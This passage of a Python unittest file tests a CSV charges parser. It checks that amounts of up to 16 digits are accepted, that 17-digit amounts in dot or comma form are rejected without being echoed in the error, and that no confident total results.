    _OK_DOT_FRAC = "12345678901234.56"  # 14+2=16
    _BAD_DOT_INT = "12345678901234567"  # 17
    _BAD_DOT_FRAC = "123456789012345.67"  # 15+2=17
    _BAD_DOT_QA = "12345678901234567.89"  # 17+2=19 (QA probe)
    _OK_COMMA = "12345678901234,56"  # 16 (comma-decimal call site)
    _BAD_COMMA = "123456789012345,67"  # 17

    def _charges_csv(self, amount: str) -> str:
        # Quote the amount so comma-decimal forms are one CSV field.
        return (
            "date,merchant_alias,category,amount_eur,currency,note\n"
            f'2026-11-03,Cafe Alba,dining,"{amount}",EUR,synthetic\n'
        )

    def _monthly_csv(self, amount: str) -> str:
        return (
            "month,total_eur,currency,note\n"
            f'2026-11,"{amount}",EUR,synthetic\n'
        )

    def test_parse_amount_token_accepts_exactly_16_digits(self) -> None:
        for token in (self._OK_DOT_INT, self._OK_DOT_FRAC):
            with self.subTest(token=token):
                amount, warnings = parse_amount_token(
                    token, row_id="charge-1", label="amount_eur"
                )
                self.assertIsNotNone(amount)
                self.assertEqual(warnings, ())

        amount, warnings = parse_amount_token(
            self._OK_COMMA, row_id="charge-1", label="amount_eur"
        )
        self.assertIsNotNone(amount)
        self.assertEqual(len(warnings), 1)
        self.assertEqual(warnings[0].code, WARNING_LOCALE_AMOUNT)

    def test_parse_amount_token_refuses_17_digits_dot_and_comma(self) -> None:
        for token in (self._BAD_DOT_INT, self._BAD_DOT_FRAC, self._BAD_DOT_QA):
            with self.subTest(token=token):
                with self.assertRaises(OnlyWhenCsvError) as ctx:
                    parse_amount_token(
                        token, row_id="charge-1", label="amount_eur"
                    )
                err = str(ctx.exception).lower()
                self.assertRegex(err, r"max digits")
                self.assertNotIn(token, str(ctx.exception))

        with self.assertRaises(OnlyWhenCsvError) as ctx_comma:
            parse_amount_token(
                self._BAD_COMMA, row_id="charge-1", label="amount_eur"
            )
        self.assertRegex(str(ctx_comma.exception).lower(), r"max digits")
        self.assertNotIn(self._BAD_COMMA, str(ctx_comma.exception))

    def test_analyze_charges_refuses_oversize_digits_no_confident_total(
        self,
    ) -> None:
        ok = analyze_charges_csv_text(self._charges_csv(self._OK_DOT_FRAC))
        self.assertEqual(len(ok.rows), 1)
        self.assertTrue(ok.total.confident)
        self.assertEqual(ok.total.amount, Decimal(self._OK_DOT_FRAC))

        for amount in (
            self._BAD_DOT_INT,
            self._BAD_DOT_FRAC,
            self._BAD_DOT_QA,
            self._BAD_COMMA,
        ):
            with self.subTest(amount=amount):
                with self.assertRaises(OnlyWhenCsvError) as ctx:
                    analyze_charges_csv_text(self._charges_csv(amount))
                self.assertRegex(str(ctx.exception).lower(), r"max digits")
                # No analysis object — cannot produce a confident CurrencyTotal.
                self.assertNotIn(amount, str(ctx.exception))

    def test_analyze_monthly_refuses_oversize_digits_no_confident_total(
        self,
    ) -> None:
        ok = analyze_monthly_totals_csv_text(self._monthly_csv(self._OK_DOT_FRAC))
        self.assertEqual(len(ok.rows), 1)
        self.assertTrue(ok.total.confident)
        self.assertEqual(ok.total.amount, Decimal(self._OK_DOT_FRAC))

        for amount in (
            self._BAD_DOT_INT,
            self._BAD_DOT_FRAC,
            self._BAD_DOT_QA,
            self._BAD_COMMA,
        ):
            with self.subTest(amount=amount):
                with self.assertRaises(OnlyWhenCsvError) as ctx:
                    analyze_monthly_totals_csv_text(self._monthly_csv(amount))
                self.assertRegex(str(ctx.exception).lower(), r"max digits")
                self.assertNotIn(amount, str(ctx.exception))


if __name__ == "__main__":
    unittest.main()
